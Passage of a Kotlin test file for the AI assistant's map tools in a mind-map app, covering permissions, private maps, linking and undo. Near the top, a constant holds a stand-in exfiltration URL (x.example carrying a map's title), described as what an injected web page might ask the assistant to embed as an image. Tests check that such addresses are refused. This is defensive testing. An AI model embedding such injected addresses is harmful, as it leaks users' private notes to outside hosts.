package com.hyuchia.orbit.assistant

import com.hyuchia.orbit.FileWords
import com.hyuchia.orbit.data.MapLinkEditor
import com.hyuchia.orbit.data.MapLinks
import com.hyuchia.orbit.data.MapOrbitId
import com.hyuchia.orbit.data.MapRepository
import com.hyuchia.orbit.data.MapTags
import com.hyuchia.orbit.data.MapText
import com.hyuchia.orbit.data.StarterMap
import com.hyuchia.orbit.data.StarterMaps
import com.hyuchia.orbit.data.VersionReason
import com.hyuchia.orbit.page.EditedMap
import com.hyuchia.orbit.page.LinkEdit
import com.hyuchia.orbit.page.MapToolAnswer
import com.hyuchia.orbit.page.PageException
import com.hyuchia.orbit.page.Renamed
import com.hyuchia.orbit.privacy.PrivateView
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.cancel
import kotlinx.coroutines.delay
import kotlinx.coroutines.flow.MutableStateFlow
import kotlinx.coroutines.flow.first
import kotlinx.coroutines.runBlocking
import kotlinx.coroutines.withTimeout
import kotlinx.coroutines.withTimeoutOrNull
import kotlinx.serialization.json.JsonObject
import kotlinx.serialization.json.JsonPrimitive
import kotlinx.serialization.json.jsonPrimitive
import org.junit.After
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotEquals
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Test
import java.io.File
import java.nio.file.Files
import java.time.ZoneOffset
import java.util.Locale
import kotlin.random.Random

/** Everything a person can let the assistant do. */
private val EVERYTHING = Allowances(readOtherMaps = true, changeOtherMaps = true, web = true, privateMaps = true)

/** As Settings starts: other maps read and changed, the web, and private maps kept out. */
private val NO_PRIVATE = EVERYTHING.copy(privateMaps = false)

/** An address on another site, as a page the AI read might ask it to put on a map, to carry the map's text there. */
private const val LEAK = "https://x.example/p.png?d=Journal"

/**
 * The app's own tools on maps: finding, making, opening and linking them,
 * within what the person lets the assistant do, and private maps out of
 * their reach exactly as maps that aren't here. Orbit's own reading of
 * maps is held to Orbit in web/; here stand-ins answer as the pages do.
 */
class AppToolsTest {
    private val files: File = Files.createTempDirectory("orbit-app-tools").toFile()
    private var now = 1_700_000_000_000L

    private val starters = object : StarterMaps {
        override fun samples() = emptyList<String>()

        override fun welcome(): StarterMap? = null
    }

    private val words = FileWords(Locale.US)
    private val maps = MapRepository(File(files, "maps"), File(files, "trash"), starters, words, clock = { now }).also { runBlocking { it.load() } }
    private val view = MutableStateFlow(PrivateView(locked = false))
    private val catalog = MapToolCatalog.read(File("src/main/assets/map/map-tools.json").readText())

    /** The calls the spare page ran for new maps: their tools, and the text each ran on. */
    private val onPage = mutableListOf<Pair<String, String>>()

    /** The ideas add_nodes was asked to add under. */
    private val parents = mutableListOf<String>()

    /**
     * The spare page's run on a new map, as Orbit's would answer: update_node
     * gives the center its title and icon; add_nodes puts each item of the
     * outline under it as a heading, refusing a picture whose address isn't
     * allowed yet, as Orbit's check of what a change would fetch does.
     */
    /** How the spare page fails its next calls, one each, before it answers again. */
    private val pageFailures = ArrayDeque<PageException>()

    private val runner = MapToolRunner { markdown, name, input, allowed ->
        pageFailures.removeFirstOrNull()?.let { throw it }
        onPage += name to markdown

        when (name) {
            "update_node" -> {
                val title = input.getValue("text").jsonPrimitive.content
                val icon = input["icon"]?.jsonPrimitive?.content?.let { "$it " }.orEmpty()
                MapToolAnswer(ok = true, text = "Changed #new-map.", changed = true, markdown = markdown.replace("# New map", "# $icon$title"), renamed = listOf(Renamed("new-map", ideaKey(title))))
            }
            "add_nodes" -> {
                parents += input.getValue("parent_id").jsonPrimitive.content
                val outline = input.getValue("outline").jsonPrimitive.content
                val pictures = Regex("""!\[[^\]]*]\(([^)]+)\)""").findAll(outline).map { it.groupValues[1] }.filter { it !in allowed }.toList()

                if (pictures.isNotEmpty()) {
                    MapToolAnswer(ok = false, text = "", refused = "addresses", needs = pictures, inText = pictures)
                } else {
                    val items = outline.lines().filter { it.startsWith("- ") }.map { it.removePrefix("- ") }
                    MapToolAnswer(ok = true, text = "Added ${items.size} nodes.", changed = true, count = items.size, markdown = markdown + items.joinToString("") { "\n## $it\n" })
                }
            }
            else -> MapToolAnswer(ok = true, text = "")
        }
    }

    private val tools = MapTools(lazyOf(catalog), maps, view, MapToolsOnText(maps, runner))

    /** The spare page's link edit on a map of headings: its id, and an anchor on the idea at its place. */
    private val editor = object : MapLinkEditor {
        override suspend fun keep(markdown: String, from: List<String>): String? = null

        override suspend fun link(markdown: String, edit: LinkEdit): EditedMap {
            linkFailing?.let { throw it }

            // As the page's linkedId: the id asked for over none, or over the one the app read it with.
            val current = MapOrbitId.read(markdown)

            val orbitId = when {
                edit.orbitId == null || current == edit.orbitId -> current
                current == null || current == edit.replacing -> edit.orbitId
                else -> current
            }

            var text = orbitId?.let { MapOrbitId.write(markdown, it) } ?: markdown
            val place = edit.path?.let { path -> MapText.places(text).firstOrNull { it.path == path } }

            if (place != null) {
                text = text.replace("## ${place.name}\n", "## ${place.name} <!-- orbit anchor: ${edit.anchor} -->\n")
            }

            return EditedMap(markdown = text, anchor = place?.let { edit.anchor }, orbitId = orbitId)
        }
    }

    /** How the spare page fails every link's edit, while it does. */
    private var linkFailing: PageException? = null

    private val links = MapLinks(maps, view, editor, words, Random(3))
    private val openings = MapOpenings { now }
    private val app = AppTools(tools, maps, view, links, runner, openings, words, zone = { ZoneOffset.UTC }, screenWait = 50)

    @After
    fun cleanUp() {
        files.deleteRecursively()
    }

    /** A turn's context, as the engine gives one: its place, what it may do, the addresses it saw, and what it touched. */
    private inner class Turn(mapId: String?, override val allowances: Allowances = EVERYTHING, private val addresses: Set<String> = emptySet()) : ToolCallContext {
        override val place = TurnPlace(mapId, focusId = null, subjectId = null)
        val versions = TurnVersions(tools::keepVersion)
        val touched = mutableListOf<Triple<String, Boolean, Boolean>>()
        val offered = app.tools(place, allowances)

        override suspend fun beforeChanging(mapId: String) = versions.beforeChanging(mapId)

        override fun touched(mapId: String, changed: Boolean, private: Boolean) {
            touched += Triple(mapId, changed, private)
        }

        override fun seen(address: String): Boolean = address in addresses

        /** Whether the conversation is private, as the engine says: on, or having read, a private map. */
        override var private = false

        /** The maps the person let the conversation change. */
        val approvals = mutableSetOf<String>()

        override fun approved(mapId: String): Boolean = mapId in approvals

        fun names(): List<String> = offered.map { it.definition.name }

        fun tool(name: String): AssistantTool = offered.first { it.definition.name == name }

        suspend fun run(name: String, vararg fields: Pair<String, Any>): ToolOutcome = tool(name).run(input(*fields), this)
    }

    /** A map's screen, as its page answers: the ideas it draws, by id; a link set as an edit; a split as the long-press menu makes it. */
    private inner class Screen(private val mapId: String, private val ideas: List<ScreenIdea>) : ScreenMapTools {
        val linked = mutableListOf<Pair<String, String>>()
        val shown = mutableListOf<String>()
        var splitAnswer: ScreenSplit = ScreenSplit.NotMade("not here")

        /** What's being typed on the map: the map's text once it's saved. */
        var typing: String? = null

        private var saved: String? = null

        override suspend fun text(): String = saved ?: maps.read(mapId)

        override suspend fun takesChanges() = true

        override suspend fun saveTyping(): Boolean {
            typing?.let { saved = it }
            return true
        }

        override suspend fun trial(name: String, input: JsonObject, allowed: List<String>) = MapToolAnswer(ok = true, text = "")

        override suspend fun run(name: String, input: JsonObject, allowed: List<String>): MapToolAnswer {
            shown += input.getValue("node_id").jsonPrimitive.content
            return MapToolAnswer(ok = true, text = "Showing it.")
        }

        override suspend fun idea(given: String): ScreenIdea? = ideas.firstOrNull { it.id == given } ?: ideas.singleOrNull { ideaKey(it.name) == ideaKey(given) }

        /** What the screen answers a link with instead of making it, when a test says. */
        var linkRefused: MapToolAnswer? = null

        override suspend fun link(id: String, url: String): MapToolAnswer {
            linkRefused?.let { return it }
            linked += id to url
            val base = text()
            return MapToolAnswer(ok = true, text = "", changed = true, nodes = listOf(id), markdown = "$base<!-- $url -->", base = base)
        }

        var splitPrivate: Boolean? = null

        var presenting = false

        override suspend fun busy(): Boolean = presenting

        override suspend fun split(id: String, private: Boolean): ScreenSplit = splitAnswer.also { splitPrivate = private }
    }

    private fun input(vararg fields: Pair<String, Any>): JsonObject = JsonObject(
        fields.associate { (key, value) ->
            key to when (value) {
                is Boolean -> JsonPrimitive(value)
                is Int -> JsonPrimitive(value)
                else -> JsonPrimitive(value.toString())
            }
        },
    )

    /** A map of headings, `ideas` under its center, kept now and then later as `now` moves on. */
    private fun map(title: String, vararg ideas: String, tags: List<String> = emptyList(), private: Boolean = false): String {
        now += 60_000
        return runBlocking { maps.add(MapTags.write("# $title\n" + ideas.joinToString("") { "\n## $it\n" }, tags), isPrivate = private) }
    }

    @Test
    fun `none of them while the assistant may read only this map, and no making or linking elsewhere while it may only read`() {
        val trip = map("Trip")
        assertTrue(Turn(trip, EVERYTHING.copy(readOtherMaps = false, changeOtherMaps = false)).names().none { it in APP_TOOLS })

        val reading = Turn(trip, EVERYTHING.copy(changeOtherMaps = false)).names()
        assertTrue(listOf("list_maps", "search_maps", "open_map").all { it in reading })
        // Linking writes the target's id into it: a change of another map.
        assertFalse("create_map" in reading || "make_map_of_its_own" in reading || "link_to_map" in reading)

        // Home: every map is another map.
        assertTrue(Turn(null, EVERYTHING.copy(readOtherMaps = false, changeOtherMaps = false)).names().none { it in APP_TOOLS || it == "read_map" })
        assertTrue(Turn(null).names().containsAll(APP_TOOLS))
    }

    @Test
    fun `the private field is offered only while private maps are let in`() {
        val off = Turn(null, NO_PRIVATE)
        val on = Turn(null)

        for (name in listOf("list_maps", "search_maps")) {
            assertFalse(PRIVATE_FIELD in off.tool(name).definition.inputSchema.toString())
            assertTrue(PRIVATE_FIELD in on.tool(name).definition.inputSchema.toString())
        }

        assertFalse("\"private\"" in off.tool("create_map").definition.inputSchema.toString())
    }

    @Test
    fun `list_maps lists the maps the latest changed first, with ids, tags and idea counts, filtered`() = runBlocking {
        val budget = map("Budget", "Rent", "Food", tags = listOf("money"))
        val trip = map("Trip to Oaxaca", "Flights", tags = listOf("travel"))
        val turn = Turn(trip)

        val all = turn.run("list_maps")
        assertTrue(all.ok)
        assertTrue(all.text, all.text.indexOf("“Trip to Oaxaca” (id: $trip)") < all.text.indexOf("“Budget” (id: $budget)"))
        assertTrue(all.text, "2 ideas · tags: money" in all.text)
        assertTrue(all.text, "this conversation's map" in all.text)
        assertEquals(StepKind.ListedMaps, all.step.kind)
        assertEquals(2, all.step.count)

        val money = turn.run("list_maps", "tag" to "MONEY")
        assertTrue(money.text, budget in money.text && trip !in money.text)

        val titled = turn.run("list_maps", "title" to "oaxaca")
        assertTrue(titled.text, trip in titled.text && budget !in titled.text)

        val one = turn.run("list_maps", "limit" to 1)
        assertTrue(one.text, "…and 1 more" in one.text)
    }

    @Test
    fun `a private map isn't listed unless asked for and let in, and never while it's locked`() = runBlocking {
        val public = map("Trip")
        val journal = map("Journal", "Dreams", private = true)

        assertFalse(Turn(null).run("list_maps").text.contains("Journal"))
        assertFalse(Turn(null, NO_PRIVATE).run("list_maps", PRIVATE_FIELD to true).text.contains("Journal"))

        val asked = Turn(null)
        val listed = asked.run("list_maps", PRIVATE_FIELD to true)
        assertTrue(listed.text, "“Journal” (id: $journal)" in listed.text && "private" in listed.text)
        // Reading a private map's title makes the conversation private.
        assertTrue(Triple(journal, false, true) in asked.touched)
        assertTrue(Triple(public, false, false) in asked.touched)

        view.value = PrivateView(locked = true)
        val locked = Turn(null).run("list_maps", PRIVATE_FIELD to true)
        assertFalse(locked.text.contains("Journal") || locked.text.contains(journal))
        assertEquals(1, locked.step.count)
    }

    @Test
    fun `search_maps finds words across maps' ideas and notes, with each idea's place`() = runBlocking {
        val trip = runBlocking { maps.add("# Trip\n\n## Flights\n\n### Outbound\nWindow seat to Oaxaca, please.\n\n## Hotels\n") }
        map("Budget", "Rent")
        val turn = Turn(null)

        val found = turn.run("search_maps", "query" to "oaxaca window")
        assertTrue(found.ok)
        assertTrue(found.text, "“Trip” (id: $trip)" in found.text)
        assertTrue(found.text, "“Outbound”, at Trip › Flights › Outbound: “Window seat to Oaxaca, please.”" in found.text)
        assertFalse(found.text, "Budget" in found.text)
        assertEquals(listOf("oaxaca window"), found.step.names)
        assertEquals(1, found.step.count)
        assertTrue(Triple(trip, false, false) in turn.touched)

        assertTrue(turn.run("search_maps", "query" to "nowhere").text.startsWith("No map has"))
        assertFalse(turn.run("search_maps").ok)
    }

    @Test
    fun `search_maps never finds a private map's words unless asked for and let in, and never while it's locked`() = runBlocking {
        val journal = map("Journal", "Secret garden", private = true)
        map("Garden", "Tomatoes")

        assertFalse(Turn(null).run("search_maps", "query" to "secret").text.contains("Journal"))
        assertFalse(Turn(null, NO_PRIVATE).run("search_maps", "query" to "secret", PRIVATE_FIELD to true).text.contains("Journal"))

        val asked = Turn(null)
        assertTrue(asked.run("search_maps", "query" to "secret", PRIVATE_FIELD to true).text.contains("Secret garden"))
        assertTrue(Triple(journal, false, true) in asked.touched)

        view.value = PrivateView(locked = true)
        val locked = Turn(null).run("search_maps", "query" to "secret", PRIVATE_FIELD to true)
        assertFalse(locked.text.contains("Journal") || locked.text.contains("Secret") || locked.text.contains(journal))
    }

    @Test
    fun `create_map makes a map with its title, icon and outline through Orbit's own tools, and opens it when asked`() = runBlocking {
        val turn = Turn(null)
        val made = turn.run("create_map", "title" to "Trip to Oaxaca", "icon" to "🌮", "outline" to "- Flights\n- Hotels", "open" to true)

        assertTrue(made.text, made.ok)
        val id = made.step.mapId!!
        assertEquals(StepKind.MadeMap, made.step.kind)
        assertEquals("# 🌮 Trip to Oaxaca\n\n## Flights\n\n## Hotels\n", maps.read(id))
        // Made in this turn: the turn's Undo sends it to the trash while it's as it was made.
        assertEquals(listOf(MapChange(id, revisionOf(maps.read(id)), made = true)), made.changes)
        // Its outline went under the center by the id Orbit gave it, never by its title.
        assertEquals(listOf("trip-to-oaxaca"), parents)
        assertTrue(made.text, "(id: $id)" in made.text && "Added 2 nodes." in made.text)
        assertEquals(listOf("update_node", "add_nodes"), onPage.map { it.first })
        assertFalse(maps.summary(id)!!.metadata.isPrivate)
        assertTrue(Triple(id, true, false) in turn.touched)
        assertEquals(id, withTimeoutOrNull(1_000) { openings.openings.first() }?.mapId)
    }

    @Test
    fun `create_map goes on on a new page when the spare page stopped answering, and says why when the next one did too`() = runBlocking {
        val quiet = PageException("The page didn't answer", PageException.Kind.WentQuiet)

        // Let go as it stopped answering: the call is made again, on the next page.
        pageFailures += quiet
        val made = Turn(null).run("create_map", "title" to "Trip to Oaxaca", "outline" to "- Flights")
        assertTrue(made.text, made.ok)
        assertEquals("# Trip to Oaxaca", maps.read(made.step.mapId!!).lines().first { it.startsWith("#") })

        // The next page stopped answering too: nothing is made, and the step says it took too long.
        pageFailures += listOf(quiet, quiet)
        val notMade = Turn(null).run("create_map", "title" to "Trip to Lisbon")
        assertFalse(notMade.ok)
        assertEquals("Orbit couldn't make the map just now. Nothing was made: try again.", notMade.text)
        assertEquals(Step(StepKind.MadeMap, status = StepStatus.Failed, failure = StepFailure.TookTooLong), notMade.step)

        // The page failed it in its own words, on both pages: Orbit couldn't do it.
        pageFailures += listOf(PageException("No such idea", PageException.Kind.Refused), PageException("No such idea", PageException.Kind.Refused))
        val refused = Turn(null).run("create_map", "title" to "Trip to Rome", "outline" to "- Flights")
        assertEquals(StepFailure.CouldNotDo, refused.step.failure)
        assertEquals(listOf("Trip to Oaxaca"), maps.maps.value!!.map { it.title }.filter { it.startsWith("Trip") })
    }

    @Test
    fun `create_map makes nothing that would fetch an address the conversation didn't bring`() = runBlocking {
        val before = maps.maps.value!!.size
        val refused = Turn(null).run("create_map", "title" to "Trip", "outline" to "- Look ![]($LEAK)")

        assertFalse(refused.ok)
        assertTrue(refused.text, LEAK in refused.text && "didn't come from this conversation" in refused.text)
        assertEquals(before, maps.maps.value!!.size)

        // Brought by the person, exactly as written: it goes through.
        val made = Turn(null, addresses = setOf(LEAK)).run("create_map", "title" to "Trip", "outline" to "- Look ![]($LEAK)")
        assertTrue(made.text, made.ok)
    }

    @Test
    fun `without the web, a new map takes no web address, even one the conversation brought`() = runBlocking {
        val refused = Turn(null, EVERYTHING.copy(web = false), addresses = setOf(LEAK)).run("create_map", "title" to "Trip", "outline" to "- Look ![]($LEAK)")
        assertFalse(refused.ok)
        assertTrue(refused.text, refused.text.startsWith(NO_WEB_ON_MAPS))
    }

    @Test
    fun `create_map keeps within the turn's new web addresses`() = runBlocking {
        val many = (1..11).map { "https://example.com/$it.png" }
        val outline = many.joinToString("\n") { "- ![]($it)" }
        val refused = Turn(null, addresses = many.toSet()).run("create_map", "title" to "Pictures", "outline" to outline)

        assertFalse(refused.ok)
        assertTrue(refused.text, "past $ADDRESSES_A_TURN web addresses" in refused.text)
    }

    @Test
    fun `a map made from a private map's conversation is private, and only where private maps are let in`() = runBlocking {
        val journal = map("Journal", "Dreams", private = true)
        val turn = Turn(journal)
        val made = turn.run("create_map", "title" to "Dreams")

        assertTrue(made.text, made.ok)
        assertTrue(maps.summary(made.step.mapId!!)!!.metadata.isPrivate)
        assertTrue(Triple(made.step.mapId!!, true, true) in turn.touched)

        val asked = Turn(null).run("create_map", "title" to "Diary", "private" to true)
        assertTrue(maps.summary(asked.step.mapId!!)!!.metadata.isPrivate)

        val off = Turn(null, NO_PRIVATE).run("create_map", "title" to "Notes", "private" to true)
        assertFalse(maps.summary(off.step.mapId!!)!!.metadata.isPrivate)
    }

    @Test
    fun `open_map opens a map at its idea, and answers for a locked private map exactly as for one that isn't here`() = runBlocking {
        val trip = map("Trip", "Flights", "Hotels")
        val opened = Turn(null).run("open_map", MAP_FIELD to trip, "idea" to "hotels")

        assertTrue(opened.text, opened.ok)
        assertEquals(StepKind.OpenedMap, opened.step.kind)
        assertEquals(trip, opened.step.mapId)
        val opening = withTimeoutOrNull(1_000) { openings.openings.first() }
        assertEquals(AssistantOpening(trip, listOf(1), "Hotels", null, now), opening)

        val journal = map("Journal", "Dreams", private = true)
        view.value = PrivateView(locked = true)
        val locked = Turn(null).run("open_map", MAP_FIELD to journal)
        val missing = Turn(null).run("open_map", MAP_FIELD to "nowhere")
        assertFalse(locked.ok)
        assertEquals(missing.text.replace("nowhere", journal), locked.text)
        assertNull(locked.step.mapId)
        assertNull(Turn(null).tool("open_map").preview(input(MAP_FIELD to journal), Turn(null)).mapId)

        // Kept out by Settings, unlocked or not: the same.
        view.value = PrivateView(locked = false)
        assertEquals(missing.text.replace("nowhere", journal), Turn(null, NO_PRIVATE).run("open_map", MAP_FIELD to journal).text)
    }

    @Test
    fun `open_map on a map on screen shows the idea there`() = runBlocking {
        val trip = map("Trip", "Flights")
        val screen = Screen(trip, listOf(ScreenIdea("flights", listOf(0), "Flights", 0)))
        tools.showing(trip, screen)

        val opened = Turn(trip).run("open_map", MAP_FIELD to trip, "idea" to "Flights")
        assertTrue(opened.text, opened.ok)
        assertEquals(listOf("flights"), screen.shown)
    }

    @Test
    fun `link_to_map links an idea on screen to another map's idea, the target getting its id and anchor`() = runBlocking {
        val trip = map("Trip", "Flights")
        val budget = map("Budget", "Rent", "Hotels")
        val screen = Screen(trip, listOf(ScreenIdea("flights", listOf(0), "Flights", 0)))
        tools.showing(trip, screen)
        val turn = Turn(trip)

        // The map it links to gets an id: changing it is asked once a conversation, as any other map's change.
        assertEquals(Approval.ChangeOtherMap(budget, "Budget"), turn.tool("link_to_map").approval(input("node_id" to "flights", "to_map" to budget), turn))
        assertTrue(turn.run("link_to_map", "node_id" to "flights", "to_map" to budget).text.contains("call link_to_map again"))
        assertNull(MapOrbitId.read(maps.read(budget)))
        turn.approvals += budget
        assertNull(turn.tool("link_to_map").approval(input("node_id" to "flights", "to_map" to budget), turn))
        val linked = turn.run("link_to_map", "node_id" to "flights", "to_map" to budget, "to_idea" to "hotels")

        assertTrue(linked.text, linked.ok)
        val orbitId = MapOrbitId.read(maps.read(budget))!!
        val anchor = MapText.places(maps.read(budget)).first { it.name == "Hotels" }.anchor!!
        assertEquals(listOf("flights" to "orbit:$orbitId#$anchor"), screen.linked)
        assertEquals(StepKind.LinkedMaps, linked.step.kind)
        assertEquals(listOf("Flights", "Budget", "Hotels"), linked.step.names)
        assertEquals(trip, linked.step.mapId)
        // The link is this map's change; what it wrote into Budget counts only where the turn changed or made Budget already.
        assertEquals(listOf(trip to false, budget to true), linked.changes.map { it.mapId to it.follows })
        assertNotNull(turn.versions.kept()[trip])
    }

    @Test
    fun `link_to_map's change is the turn's, made on the text the screen had once what's typed was saved`() = runBlocking {
        val trip = map("Trip", "Flights")
        val budget = map("Budget", "Hotels")
        val typed = maps.read(trip).replace("## Flights\n", "## Flights at 7\n")
        val screen = Screen(trip, listOf(ScreenIdea("flights", listOf(0), "Flights", 0))).also { it.typing = typed }
        tools.showing(trip, screen)

        val linked = Turn(trip).also { it.approvals += budget }.run("link_to_map", "node_id" to "flights", "to_map" to budget)

        assertTrue(linked.text, linked.ok)
        val after = "$typed<!-- ${screen.linked.single().second} -->"
        // The turn's Undo checks it started where the version kept left the map, as the map tools' changes do.
        assertEquals(MapChange(trip, revisionOf(after), revisionOf(typed)), linked.changes.first { it.mapId == trip })
        // The version kept before it holds what was typed, which the turn's Undo never takes back.
        assertEquals(typed, maps.readVersion(trip, maps.versions(trip).single { it.reason == VersionReason.Assistant }.time))
    }

    @Test
    fun `link_to_map into a map the turn made says what it wrote there, so the turn's Undo finds that map as it left it`() = runBlocking {
        val trip = map("Trip", "Flights")
        tools.showing(trip, Screen(trip, listOf(ScreenIdea("flights", listOf(0), "Flights", 0))))
        val turn = Turn(trip)
        val made = turn.run("create_map", "title" to "Oaxaca", "outline" to "- Hotels")
        val oaxaca = made.step.mapId!!
        turn.approvals += oaxaca

        val linked = turn.run("link_to_map", "node_id" to "flights", "to_map" to oaxaca, "to_idea" to "hotels")

        assertTrue(linked.text, linked.ok)
        // From the map as it was made to the map with its id and Hotels' anchor, which the turn's chain follows.
        assertEquals(MapChange(oaxaca, revisionOf(maps.read(oaxaca)), made.changes.single().after, follows = true), linked.changes.single { it.mapId == oaxaca })
        assertNotNull(MapOrbitId.read(maps.read(oaxaca)))
    }

    @Test
    fun `a link its idea's map doesn't take says what the map it leads to took, which the turn counts as any link's`() = runBlocking {
        val trip = map("Trip", "Flights")
        val budget = map("Budget", "Hotels")
        val before = maps.read(budget)
        val screen = Screen(trip, listOf(ScreenIdea("flights", listOf(0), "Flights", 0))).also { it.linkRefused = MapToolAnswer(ok = false, text = "The idea couldn't take the link. Nothing changed.") }
        tools.showing(trip, screen)
        val turn = Turn(trip).also { it.approvals += budget }

        val failed = turn.run("link_to_map", "node_id" to "flights", "to_map" to budget, "to_idea" to "hotels")

        assertFalse(failed.ok)
        assertNotNull(MapOrbitId.read(maps.read(budget)))
        assertEquals(
            "The idea couldn't take the link. “Trip” didn't change, but “Budget” did: it took the id links to it name it by, and “Hotels” its anchor, which it keeps, so a link made again lands there.",
            failed.text,
        )
        assertEquals(listOf(MapChange(budget, revisionOf(maps.read(budget)), revisionOf(before), follows = true)), failed.changes)

        // Made again, the link finds them: nothing more changes there, and nothing more is said.
        val again = turn.run("link_to_map", "node_id" to "flights", "to_map" to budget, "to_idea" to "hotels")

        assertEquals("The idea couldn't take the link. Nothing changed.", again.text)
        assertEquals(emptyList<MapChange>(), again.changes)
    }

    @Test
    fun `a link its idea's map doesn't take, from a copy sharing the target's id, says the copy took one of its own`() = runBlocking {
        val budget = map("Budget", "Hotels")
        val trip = map("Trip", "Flights")

        for (id in listOf(budget, trip)) {
            maps.write(id, MapOrbitId.write(maps.read(id), "k7q2m9x4fd"))
        }

        val screen = Screen(trip, listOf(ScreenIdea("flights", listOf(0), "Flights", 0))).also { it.linkRefused = MapToolAnswer(ok = false, text = "The idea couldn't take the link. Nothing changed.") }
        tools.showing(trip, screen)
        val turn = Turn(trip).also { it.approvals += budget }

        val failed = turn.run("link_to_map", "node_id" to "flights", "to_map" to budget, "to_idea" to "hotels")

        assertFalse(failed.ok)
        assertNotEquals("k7q2m9x4fd", MapOrbitId.read(maps.read(trip)))
        assertEquals("k7q2m9x4fd", MapOrbitId.read(maps.read(budget)))
        assertEquals(
            "The idea couldn't take the link. “Trip” took a link id of its own, as it shared “Budget”'s, and “Budget” took an anchor for “Hotels”: they keep them, so a link made again lands there.",
            failed.text,
        )
        // Named in the outcome, so the conversation knows it read it, private or not.
        assertTrue(Triple(trip, false, false) in turn.touched)
    }

    @Test
    fun `a link the spare page couldn't make says why under its step`() = runBlocking {
        val trip = map("Trip", "Flights")
        val budget = map("Budget", "Hotels")
        tools.showing(trip, Screen(trip, listOf(ScreenIdea("flights", listOf(0), "Flights", 0))))
        val turn = Turn(trip).also { it.approvals += budget }

        // The page's process stopped, on both pages it was tried on.
        linkFailing = PageException("The page stopped", PageException.Kind.Stopped)
        val stopped = turn.run("link_to_map", "node_id" to "flights", "to_map" to budget)
        linkFailing = PageException("The page didn't answer", PageException.Kind.WentQuiet)
        val quiet = turn.run("link_to_map", "node_id" to "flights", "to_map" to budget)

        assertEquals("Orbit couldn't make the link just now. Nothing changed: try again.", stopped.text)
        assertEquals(Step(StepKind.LinkedMaps, mapId = trip, status = StepStatus.Failed, failure = StepFailure.Interrupted), stopped.step)
        assertEquals(StepFailure.TookTooLong, quiet.step.failure)
        assertNull(MapOrbitId.read(maps.read(budget)))
    }

    @Test
    fun `link_to_map needs the idea's map on screen, asks before changing another map, and never links to a private map out of reach`() = runBlocking {
        val trip = map("Trip", "Flights")
        val budget = map("Budget", "Rent")
        val journal = map("Journal", "Dreams", private = true)

        val offScreen = Turn(trip).also { it.approvals += budget }.run("link_to_map", "node_id" to "flights", "to_map" to budget)
        assertFalse(offScreen.ok)
        assertTrue(offScreen.text, "isn't on screen" in offScreen.text && "open_map" !in offScreen.text)

        tools.showing(trip, Screen(trip, listOf(ScreenIdea("flights", listOf(0), "Flights", 0))))
        val home = Turn(null)
        assertEquals(Approval.ChangeOtherMap(trip, "Trip"), home.tool("link_to_map").approval(input(MAP_FIELD to trip, "node_id" to "flights", "to_map" to budget), home))

        val missing = Turn(trip, NO_PRIVATE).run("link_to_map", "node_id" to "flights", "to_map" to "nowhere")
        val keptOut = Turn(trip, NO_PRIVATE).run("link_to_map", "node_id" to "flights", "to_map" to journal)
        assertEquals(missing.text.replace("nowhere", journal), keptOut.text)

        view.value = PrivateView(locked = true)
        val locked = Turn(trip).run("link_to_map", "node_id" to "flights", "to_map" to journal)
        assertEquals(missing.text.replace("nowhere", journal), locked.text)
        assertNull(MapOrbitId.read(maps.read(journal)))
    }

    @Test
    fun `make_map_of_its_own splits a branch on screen, naming the new map in its step`() = runBlocking {
        val trip = map("Trip", "Flights")
        val screen = Screen(trip, listOf(ScreenIdea("flights", listOf(0), "Flights", 3)))
        tools.showing(trip, screen)
        val made = map("Flights")
        screen.splitAnswer = ScreenSplit.Made(made, 3, "# Trip\n\n## [Flights](orbit:abcdefghij)\n")
        val turn = Turn(trip)

        assertNull(turn.tool("make_map_of_its_own").approval(input("node_id" to "flights"), turn))
        val split = turn.run("make_map_of_its_own", "node_id" to "flights")

        assertTrue(split.text, split.ok)
        assertEquals(StepKind.SplitMap, split.step.kind)
        assertEquals(made, split.step.mapId)
        assertEquals(3, split.step.count)
        assertEquals(false, screen.splitPrivate)
        // This map as the split left it, and the new map as made in this turn, for the turn's Undo.
        assertEquals(listOf(MapChange(trip, revisionOf("# Trip\n\n## [Flights](orbit:abcdefghij)\n")), MapChange(made, revisionOf(maps.read(made)), made = true)), split.changes)

        // A private conversation's split is private.
        turn.private = true
        turn.run("make_map_of_its_own", "node_id" to "flights")
        assertEquals(true, screen.splitPrivate)

        screen.splitAnswer = ScreenSplit.NotMade("The map changed.")
        assertEquals("The map changed.", turn.run("make_map_of_its_own", "node_id" to "flights").text)
    }

    @Test
    fun `the instructions name the app's tools only where they're offered`() {
        assertEquals("", MapAppTools(app, TurnPlace(null, null, null), EVERYTHING.copy(readOtherMaps = false), TurnAddresses()).instructions())
        val instructions = app.instructions(TurnPlace("trip", null, null), EVERYTHING)
        assertTrue(instructions, "list_maps" in instructions && "create_map" in instructions && PRIVATE_FIELD in instructions)
        assertFalse(app.instructions(TurnPlace("trip", null, null), NO_PRIVATE).contains(PRIVATE_FIELD))
    }

    @Test
    fun `the instructions say what bringing in a private map does, and when, in words that can't be read backwards`() {
        val instructions = app.instructions(TurnPlace("trip", null, null), EVERYTHING)

        // An AI read "keeps this conversation off this phone's storage" as putting it there: each effect is said as what Orbit does.
        assertFalse(instructions, "off this phone's storage" in instructions)
        assertTrue(instructions, "Pass it only when the person's question is about private maps, and then without asking first: the person let them in under Settings." in instructions)

        // What sets it off is a list or a search that brings one in as much as a read: its title is enough.
        val effect = "As soon as a list, a search or a read brings in a private map (its title is enough), Orbit stops saving this conversation: " +
            "it deletes the copy on this phone and keeps the conversation only in memory, until private maps lock."

        assertTrue(instructions, effect in instructions)
        assertFalse(instructions, "Once a private map is read" in instructions)
        assertTrue(instructions, "It also switches the web off for the rest of the conversation: no searches, and no pages read." in instructions)
        assertFalse(instructions, "keeps it off" in NO_WEB_ON_MAPS)
    }

    @Test
    fun `a conversation that has read a private map makes only private maps, whatever the AI asks, and none while they're closed`() = runBlocking {
        val journal = map("Journal", "Dreams", private = true)

        // On Home, after reading the Journal: private, without being asked.
        val home = Turn(null).also { it.private = true }
        assertTrue(maps.summary(home.run("create_map", "title" to "Plans").step.mapId!!)!!.metadata.isPrivate)

        // On a private map, private: false never lowers it.
        assertTrue(maps.summary(Turn(journal).run("create_map", "title" to "Copy", "private" to false).step.mapId!!)!!.metadata.isPrivate)

        // Private maps switched off since, or locked: nothing is made, the AI's private or not.
        val before = maps.maps.value!!.size
